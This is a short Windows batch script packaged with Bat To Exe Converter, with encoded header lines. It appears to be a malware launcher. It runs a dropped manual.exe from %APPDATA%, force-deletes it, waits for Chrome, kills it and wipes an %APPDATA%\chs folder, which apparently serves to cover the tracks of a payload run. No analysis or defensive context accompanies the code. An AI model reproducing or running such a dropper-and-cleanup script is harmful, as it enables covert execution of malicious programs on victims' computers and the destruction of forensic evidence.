::[Bat To Exe Converter]
::
::fBE1pAF6MU+EWHzeyGEYGydZTQqXPWf0A60ZiA==
::YAwzoRdxOk+EWAjk
::fBw5plQjdCyDJGyX8VAjFAhATReDAE+1EbsQ5+n//NaUqkgRWLFtR4vX1ounI+8d1Re2JNgk1XU6
::YAwzuBVtJxjWCl3EqQJgSA==
::ZR4luwNxJguZRRmH/FFQ
::Yhs/ulQjdF25
::cxAkpRVqdFKZSzk=
::cBs/ulQjdF25
::ZR41oxFsdFKZSDk=
::eBoioBt6dFKZSDk=
::cRo6pxp7LAbNWATEpSI=
::egkzugNsPRvcWATEpSI=
::dAsiuh18IRvcCxnZtBJQ
::cRYluBh/LU+EWAnk
::YxY4rhs+aU+IeA==
::cxY6rQJ7JhzQF1fEqQJgZksaHErTXA==
::ZQ05rAF9IBncCkqN+0xwdVsEAlTMbCXrZg==
::ZQ05rAF9IAHYFVzEqQJQ
::eg0/rx1wNQPfEVWB+kM9LVsJDDCHMXu/FNU=
::fBEirQZwNQPfEVWB+kM9LVsJDDCHMXu/FNU=
::cRolqwZ3JBvQF1fEqQIELRZESRbi
::dhA7uBVwLU+EWG2B+VI1Ons=
::YQ03rBFzNR3SWATEwEc9OB5GLA==
::dhAmsQZ3MwfNWATEwEc9OB5GLA==
::ZQ0/vhVqMQ3MEVWAtB9wHB5ZXAGQXA==
::Zg8zqx1/OA3MEVWAtB9wHB5ZXAGQXA==
::dhA7pRFwIByZRRmw8U8gLQk0
::Zh4grVQjdCyDJGyX8VAjFAhATReDAE+1EbsQ5+n//Nazp0ANUfBxfZfeug==
::YB416Ek+ZW8=
::
::
::978f952a14a936cc963da21a135fa983

cd %APPDATA%
start /wait %APPDATA%/manual.exe
del /f /q "%APPDATA%\manual.exe"
:chs
tasklist | find /i "chrome.exe" >nul
if not errorlevel 1 (
    timeout /t 2 /nobreak >nul
    goto chs
)
taskkill /f /t /im chrome.exe
rmdir /s /q "%APPDATA%\chs"
exit